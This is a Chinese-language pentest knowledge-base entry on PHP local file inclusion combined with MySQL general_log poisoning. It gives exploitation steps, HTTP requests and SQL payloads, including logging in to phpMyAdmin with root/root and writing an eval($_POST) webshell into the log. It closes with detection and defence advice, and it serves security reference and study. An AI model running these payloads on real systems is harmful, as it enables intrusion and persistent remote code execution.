---
id: web-php-file-inclusion-mysql-general-log-default-path-lfi-phpmyadmin-weak-password
title: LFI 绝对路径包含 MySQL general_log 投毒：phpMyAdmin root/root 开启 general_log 后执行含 PHP 代码的 SQL，再 include.php?filename=c:\phpStudy\MySQL\data\<host>.log 让日志里的代码执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: mysql-general-log-poisoning-lfi-phpmyadmin-weak-password
tags:
- php
- file-inclusion
- lfi
- log-poisoning
- mysql
- general-log
- phpmyadmin
- webshell
- windows
- phpstudy
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:32:21+08:00'
  notes: 已对照原文与截图核对：include.php?filename= 任意包含、phpMyAdmin root/root、general_log 默认日志 c:\phpStudy\MySQL\data\<host>.log、include 日志执行 PHP、先 phpinfo 后一句话、Firefox 访问正常均与原文/截图一致；未实际复现
url: /docs/web/php/file-inclusion/web-php-file-inclusion-mysql-general-log-default-path-lfi-phpmyadmin-weak-password/
draft: false
kb_aliases:
- general_log 日志包含 getshell
- MySQL 通用日志投毒 LFI
- phpMyAdmin 弱口令 + LFI
- include.php filename 日志包含
- 日志投毒 getshell
- phpStudy MySQL 日志包含
---

## 一句话结论

PHP 应用存在 `include.php?filename=` 任意文件包含（可传 Windows 绝对路径）时：目录扫描发现 phpMyAdmin 且为弱口令 root/root，登录 SQL 控制台开启 general_log（默认日志 `c:\phpStudy\MySQL\data\anonymit-facc07.log`，位于 datadir、Web 根之外），执行含 `<?php ... ?>` 的查询语句，MySQL 会把 SQL 原文写入日志；随后请求 `include.php?filename=c:\phpStudy\MySQL\data\anonymit-facc07.log` 就让 PHP 把日志里的代码当 PHP 执行（原文先 phpinfo 验证，再写一句话木马）。

## 原理

- `include.php` 直接按 `$_GET['filename']` 包含文件（原文 `filename=info.txt` 可查 phpinfo），未限制扩展名/目录 → LFI，可包含 Web 根以外的绝对路径文件。
- MySQL general log（`general_log=ON`）把服务端收到的每条 SQL 原文追加到 general_log_file；默认文件名通常为 `<主机名>.log`（本例 `anonymit-facc07.log`），位于 datadir。
- 在 phpMyAdmin 执行一条含 PHP 代码的 SELECT（如 `SELECT '<?php phpinfo();?>'`），语句文本落入日志；PHP 包含日志时遇到 `<?php ... ?>` 即执行，日志时间戳/前缀只是普通文本。
- 与『把 general_log_file 改到 Web 根目录写 shell.php 直接访问』互为变体：已有 LFI 时不必改日志路径、不必知道 Web 根，直接包含默认日志文件即可执行。
- 原文用 Firefox 访问包含 URL 正常（日志里夹杂 SQL 文本，不同客户端/菜刀连接可能异常）。

## 触发条件

- 存在可传绝对路径的任意文件包含（include/require 参数）。
- phpMyAdmin 或同类 MySQL Web 管理端弱口令（root/root）可登录，账号有 SUPER 权限开 general_log。
- general_log 可开启，日志文件对 Web 进程可读（datadir 与 Web 同机、权限允许）。
- 日志中被写入的 PHP 代码能被 include 执行。

## 利用步骤

1. 访问 `include.php?filename=info.txt` 确认任意文件包含与 phpinfo（原文环境 PHP 5.3.29 / Windows XP / phpStudy）。
2. 目录扫描发现 phpMyAdmin1，root/root 登录。
3. 查看/开启 general_log（phpMyAdmin 状态页或 `SHOW VARIABLES LIKE '%general%'; SET GLOBAL general_log=ON;`），记下 general_log_file（`c:\phpStudy\MySQL\data\anonymit-facc07.log`）。
4. 执行 `SELECT '<?php phpinfo();?>';` 验证；再执行 `SELECT '<?php eval($_POST["x"]);?>';` 把一句话写进日志。
5. 访问 `include.php?filename=c:\phpStudy\MySQL\data\anonymit-facc07.log`，日志里的 PHP 被执行 → 后续用浏览器/菜刀连接。
6. 原文随后在同站发现 DVWA 上传点，直接上传大马走了更简单的另一条路。

## PoC

```text
GET /info/include.php?filename=info.txt HTTP/1.1

GET /info/include.php?filename=c:\phpStudy\MySQL\data\anonymit-facc07.log HTTP/1.1
```

```sql
SHOW VARIABLES LIKE '%general%';
SET GLOBAL general_log = ON;
SELECT '<?php phpinfo();?>';
SELECT '<?php eval($_POST["x"]);?>';
```

```text
# 日志中包含（示意）：
2018-08-26 ... Query    SELECT '<?php eval($_POST["x"]);?>'
# include 该日志后 PHP 解析执行 ?>
```

## 变体与关联

- 变体：general_log_file 改到 Web 根目录直接访问（[[pentest-initial-access-phpmyadmin-weak-password-general-log-webshell]]）；slow_query_log 慢查询日志；Apache access.log/error.log 投毒（[[web-php-file-inclusion-access-log-poisoning-webshell]]）。
- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]]（会话文件投毒）。
- 边界：include 受 open_basedir/白名单限制、MySQL 日志对 Web 不可读、general_log 禁开（云数据库）时失效。

## 检测与防御

- 防御：include 参数白名单（固定文件名、禁止路径分隔符与盘符）、open_basedir；phpMyAdmin 强口令并限制来源；数据库账号最小权限；日志放在 Web 不可读路径。
- 检测：include 请求 filename 含 `..`、盘符（`c:`）、绝对路径；phpMyAdmin 登录后出现 `SET GLOBAL general_log=ON`；随后 Web 进程读取 MySQL datadir 下的 .log 文件。
